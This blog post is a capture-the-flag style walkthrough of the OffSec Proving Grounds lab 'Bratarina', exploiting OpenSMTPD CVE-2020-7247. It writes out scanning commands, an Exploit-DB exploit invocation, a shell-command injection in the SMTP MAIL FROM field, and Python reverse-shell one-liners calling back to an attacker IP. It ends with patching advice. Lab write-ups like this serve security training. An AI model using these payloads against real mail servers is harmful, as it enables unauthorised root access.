---
layout: post
title: "Offsec Proving Grounds - Bratarina Walkthrough"
subtitle: "Medium Difficulty"
date: 2025-11-24
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, opensmtpd, cve-2020-7247, rce, smtp, linux]
img: ":2025-11-24-bratarina/Pasted-image-20251124124424.png"
image_viewer_on: true
image_lazy_loader_on: true
---

## Overview

**Challenge/Lab:** Offsec Proving Grounds - Bratarina  
**Platform:** OffSec Labs  
**Difficulty:** Medium  
**Status:** ✅ Complete

### Summary

In this walkthrough, we exploit OpenSMTPD vulnerable to CVE-2020-7247, a remote code execution vulnerability that allows unauthenticated attackers to execute arbitrary commands as root via a crafted SMTP session. This vulnerability exists due to improper handling of shell metacharacters in the MAIL FROM field.

**OS:** Linux (Ubuntu)

---

## Reconnaissance & Enumeration

### Initial Scan

We begin with a full port scan using `nmap`:

```bash
nmap -Pn -p- -O -sV -sS -sC -A 192.168.199.71
```

**Results:**

```
PORT    STATE  SERVICE     VERSION
22/tcp  open   ssh         OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
25/tcp  open   smtp        OpenSMTPD
| smtp-commands: bratarina Hello bratarina [192.168.45.245], pleased to meet you, 8BITMIME, ENHANCEDSTATUSCODES, SIZE 36700160, DSN, HELP
53/tcp  closed domain
80/tcp  open   http        nginx 1.14.0 (Ubuntu)
|_http-server-header: nginx/1.14.0 (Ubuntu)
|_http-title: Page not found - FlaskBB
445/tcp open   netbios-ssn Samba smbd 4.7.6-Ubuntu (workgroup: COFFEECORP)
```

**Findings:**
- Port 22 (SSH) - OpenSSH 7.6p1 Ubuntu
- Port 25 (SMTP) - OpenSMTPD 2.0.0
- Port 80 (HTTP) - nginx 1.14.0 running FlaskBB
- Port 445 (SMB) - Samba 4.7.6-Ubuntu

### Web Service Enumeration

Visiting the website:

![:flaskbb-home](:2025-11-24-bratarina/Pasted-image-20251124124424.png)

The site is running FlaskBB, a forum application built with Flask.

---

## Vulnerability Analysis

### Vulnerability Identified

**Type:** Remote Code Execution (CVE-2020-7247)  
**Severity:** Critical  
**Affected Versions:** OpenSMTPD < 6.6.2

**CVE-2020-7247 Description:**

smtp_mailaddr in smtp_session.c in OpenSMTPD 6.6 allows remote attackers to execute arbitrary commands as root via a crafted SMTP session, as demonstrated by shell metacharacters in a MAIL FROM field. This affects the "uncommented" default configuration. The issue exists because of an incorrect return value upon failure of input validation.

**Affected Products:**
- OpenSMTPD 6.4.0
- OpenSMTPD 6.4.1
- OpenSMTPD 6.4.2
- OpenSMTPD 6.6.0
- OpenSMTPD 6.6.1

---

## Exploitation

### Tools Used

| Tool | Purpose |
|------|---------|
| nmap | Port scanning |
| CVE-2020-7247 exploit | Automated RCE exploitation |
| telnet | Manual SMTP exploitation |
| netcat | Reverse shell listener |

### Method 1: Automated Exploitation

#### Step 1: Finding the Exploit

Search for the exploit:

```bash
searchsploit smtpd
searchsploit -m linux/remote/47984.py
```

**Exploit:** [https://www.exploit-db.com/exploits/47984](https://www.exploit-db.com/exploits/47984)

#### Step 2: Testing with Ping

Start a tcpdump listener:

```bash
sudo tcpdump -i tun0 icmp and src 192.168.199.71
```

Execute the exploit with a ping command:

```bash
python 47984.py 192.168.199.71 25 'ping -c 4 192.168.45.245'
```

Confirm ICMP traffic is received, validating command execution.

#### Step 3: Obtaining a Reverse Shell

Start a netcat listener:

```bash
nc -lvp 80
```

Execute the exploit with a Python reverse shell:

```bash
python 47984.py 192.168.199.71 25 'python -c "import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"192.168.45.245\",80));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn(\"/bin/bash\")"'
```

**Note:** Backslashes are needed to properly escape the quotes in the Python payload.

**Success!** We receive a root shell directly!

```bash
whoami
root
```

### Method 2: Manual Exploitation

#### Step 1: Connect to SMTP

```bash
telnet 192.168.199.71 25
```

#### Step 2: Start Capture

On the attacker machine:

```bash
sudo tcpdump -i tun0 icmp and src 192.168.199.71
```

#### Step 3: Execute SMTP Commands

In the SMTP session:

```
HELO x
MAIL FROM:<;ping -c 4 192.168.45.245;>
RCPT TO:<root>
DATA
<enter>
test
.
QUIT
```

**Note:** The return code should be 250 for successful command injection.

Check the tcpdump capture for ICMP traffic, confirming command execution.

#### Step 4: Reverse Shell

Instead of ping, use a reverse shell command in the MAIL FROM field:

```
MAIL FROM:<;python -c "import os,pty,socket;s=socket.socket();s.connect((\"192.168.45.245\",80));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn(\"/bin/bash\")";>
```

---

## Key Findings & Lessons Learned

### What Worked Well
- **Version disclosure** via SMTP banner helped identify the vulnerability
- **Public exploit availability** made exploitation straightforward
- **Direct root access** via SMTP RCE eliminated need for privilege escalation
- **Both automated and manual** exploitation methods worked

### Challenges Encountered
- **Challenge:** Properly escaping quotes in the Python reverse shell payload
- **Resolution:** Added backslashes to escape nested quotes

- **Challenge:** Finding an open port for the reverse shell
- **Resolution:** Port 80 worked after testing multiple ports

### Key Takeaways
- OpenSMTPD < 6.6.2 is critically vulnerable to RCE
- SMTP services can provide direct root access if vulnerable
- Shell metacharacters in SMTP fields can lead to command injection
- Always check SMTP version during enumeration
- Both automated exploits and manual techniques are valuable
- Proper payload escaping is crucial for successful exploitation

### Security Recommendations
1. **Update OpenSMTPD:** Upgrade to version 6.6.2 or later immediately
2. **Input Validation:** Properly validate and sanitize all SMTP input fields
3. **Principle of Least Privilege:** Run SMTP services with minimal required permissions
4. **Network Segmentation:** Restrict SMTP access to trusted networks only
5. **Monitoring:** Implement monitoring for suspicious SMTP activity
6. **Regular Updates:** Keep all mail server software updated
7. **Security Audits:** Regularly audit mail server configurations

---

## References

- [CVE-2020-7247 - NVD](https://nvd.nist.gov/vuln/detail/CVE-2020-7247)
- [Exploit-DB 47984](https://www.exploit-db.com/exploits/47984)
- [VK9-SEC - OpenSMTPD RCE](https://vk9-sec.com/opensmtpd-6-6-1-remote-code-execution-smtp_mailaddr-cve-2020-7247/)
- [IBM X-Force Exchange](https://exchange.xforce.ibmcloud.com/vulnerabilities/175213)
- [Packet Storm Security](https://packetstormsecurity.com/files/156137)

---

**Status:** ✅ Complete  
**Last Updated:** 2025-11-24
